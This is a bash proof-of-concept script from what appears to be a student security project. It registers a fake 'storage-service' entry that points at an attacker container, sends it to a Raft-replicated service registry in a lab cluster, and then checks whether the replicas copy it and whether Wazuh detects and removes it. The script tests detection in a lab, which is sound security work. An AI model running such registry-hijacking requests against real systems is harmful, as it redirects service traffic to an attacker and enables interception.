#!/bin/bash
# Projeto 2 — Integração P1+P2: hijacking (PoC 1 do Projeto 1) contra o registry em Raft
# Corre na VM, na raiz do SSLE-Projeto2:   bash poc-p2-hijack.sh
# Mostra: (1) o registo falso é replicado para as 3 réplicas (o Raft não autentica);
#         (2) o Projeto 1 deteta (regra 100102) e remove-o em todas.
export LC_ALL=C
MASTER="${MASTER:-10.255.255.42}"
K="incus exec k3s-master -- k3s kubectl -n ssle"
OUT=./evidencia/p2-integracao-p1; mkdir -p "$OUT"
ID="xx.evil.p2.storage-service.raft$(date +%H%M%S)"
AIP=$(incus exec attacker -- hostname -I | awk '{print $1}')
IPS=$($K get pods -l app=registry -o jsonpath='{.items[*].status.podIP}')

conta() {   # em quantas réplicas está o registo falso
  n=0
  for ip in $IPS; do
    incus exec k3s-master -- curl -s -m 2 "http://$ip:5050/services" | grep -q "$ID" && n=$((n+1))
  done
  echo $n
}

{
  echo "=== $(date '+%F %T') registo falso: $ID -> http://$AIP:9999"
  incus exec attacker -- curl -s -m 6 -w ' HTTP %{http_code}\n' -X POST "http://$MASTER:30050/register" \
    -H 'Content-Type: application/json' \
    -d "{\"name\":\"storage-service\",\"url\":\"http://$AIP:9999\",\"instance_id\":\"$ID\"}"
  T0=$(date +%s); MAX=0; REM=""
  while [ $(( $(date +%s) - T0 )) -lt 25 ]; do
    N=$(conta); echo "+$(( $(date +%s) - T0 ))s: presente em $N réplicas"
    [ "$N" -gt "$MAX" ] && MAX=$N
    [ "$N" = 0 ] && { REM=$(( $(date +%s) - T0 )); break; }
    sleep 1
  done
  echo "máximo de réplicas com o registo falso: $MAX"
  if [ -n "$REM" ]; then echo "removido de todas ao fim de ~${REM}s"
  else
    echo "NÃO foi removido em 25s: a limpar manualmente"
    incus exec attacker -- curl -s -X DELETE "http://$MASTER:30050/unregister" \
      -H 'Content-Type: application/json' -d "{\"name\":\"storage-service\",\"instance_id\":\"$ID\"}"
  fi
  sleep 5
  echo "=== log do registry"
  incus exec k3s-master -- grep -F "$ID" /var/log/registry-stream.log
  echo "=== alertas Wazuh"
  incus exec wazuh-container -- grep -F -B2 "$ID" /var/ossec/logs/alerts/alerts.log | tail -12
  echo "=== storage-service no fim"
  incus exec k3s-master -- curl -s http://localhost:30050/services | python3 -c \
    "import sys,json; print(list(json.load(sys.stdin).get('storage-service',{})))"
} 2>&1 | tee "$OUT/hijack-raft.txt"
echo "Evidência em $OUT/hijack-raft.txt"
